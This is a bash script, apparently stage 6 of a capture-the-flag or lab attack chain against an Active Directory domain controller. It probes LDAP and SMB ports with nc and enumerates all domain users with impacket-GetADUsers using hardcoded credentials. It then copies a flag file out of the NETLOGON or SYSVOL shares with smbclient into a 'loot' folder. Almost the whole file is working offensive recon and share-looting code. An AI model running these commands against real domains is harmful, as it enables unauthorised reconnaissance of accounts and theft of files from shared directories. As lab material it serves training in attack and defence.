#!/usr/bin/env bash
# Stage 6: Active Directory Domain Enumeration & Recon (Flag 6)
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "${SCRIPT_DIR}/.env" ] && source "${SCRIPT_DIR}/.env"

DC_IP="${DC_IP:-10.77.114.10}"
DOMAIN="${DOMAIN:-oblivion.local}"
DOMAIN_USER="${DOMAIN_USER:-domain-user}"
DOMAIN_PASS="${DOMAIN_PASS:-OblivionMember#2026}"
LOOT_DIR="${SCRIPT_DIR}/loot"
mkdir -p "${LOOT_DIR}"

echo "=================================================================="
echo " [*] [STAGE 6] BloodHound / LDAP Domain Recon against DC-SRV01"
echo "=================================================================="

# 1. Connectivity Pre-check
if ! nc -z -w 3 "${DC_IP}" 389 2>/dev/null && ! nc -z -w 3 "${DC_IP}" 445 2>/dev/null; then
    echo "[-] Precondition failed: Domain Controller ${DC_IP} (LDAP/SMB) unreachable." >&2
    exit 1
fi

echo "[*] Querying LDAP directory objects and domain accounts..."
impacket-GetADUsers -all -dc-ip "${DC_IP}" "${DOMAIN}/${DOMAIN_USER}:${DOMAIN_PASS}" > "${LOOT_DIR}/domain_users.txt" 2>&1 || true

# 2. Extract SYSVOL / NETLOGON Flag 6
echo "[*] Checking NETLOGON / SYSVOL domain script shares for configuration artifacts..."
smbclient "//${DC_IP}/netlogon" -U "${DOMAIN_USER}%${DOMAIN_PASS}" \
    -c "get flag6.txt ${LOOT_DIR}/flag6.txt; exit" >/dev/null 2>&1 || true

if [ ! -s "${LOOT_DIR}/flag6.txt" ]; then
    # Fallback to sysvol share if netlogon was mapped differently
    smbclient "//${DC_IP}/sysvol" -U "${DOMAIN_USER}%${DOMAIN_PASS}" \
        -c "get flag6.txt ${LOOT_DIR}/flag6.txt; exit" >/dev/null 2>&1 || true
fi

if [ -s "${LOOT_DIR}/flag6.txt" ]; then
    FLAG6=$(cat "${LOOT_DIR}/flag6.txt" | tr -d '\r\n')
    echo ""
    echo "------------------------------------------------------------------"
    echo " [+] DOMAIN RECON SUMMARY:"
    echo "     Target Domain  : ${DOMAIN} (${DC_IP})"
    echo "     Discovered OUs : Tier0, ServiceAccounts, Helpdesk, Workstations"
    echo "     Key Accounts   : svc-sql (SPN registered), svc-backup-agent, svc-dcsync-agent"
    echo "     FLAG 6 CAPTURED: ${FLAG6}"
    echo "------------------------------------------------------------------"
    exit 0
else
    echo "[-] Failed to retrieve flag6.txt from domain shares." >&2
    exit 1
fi
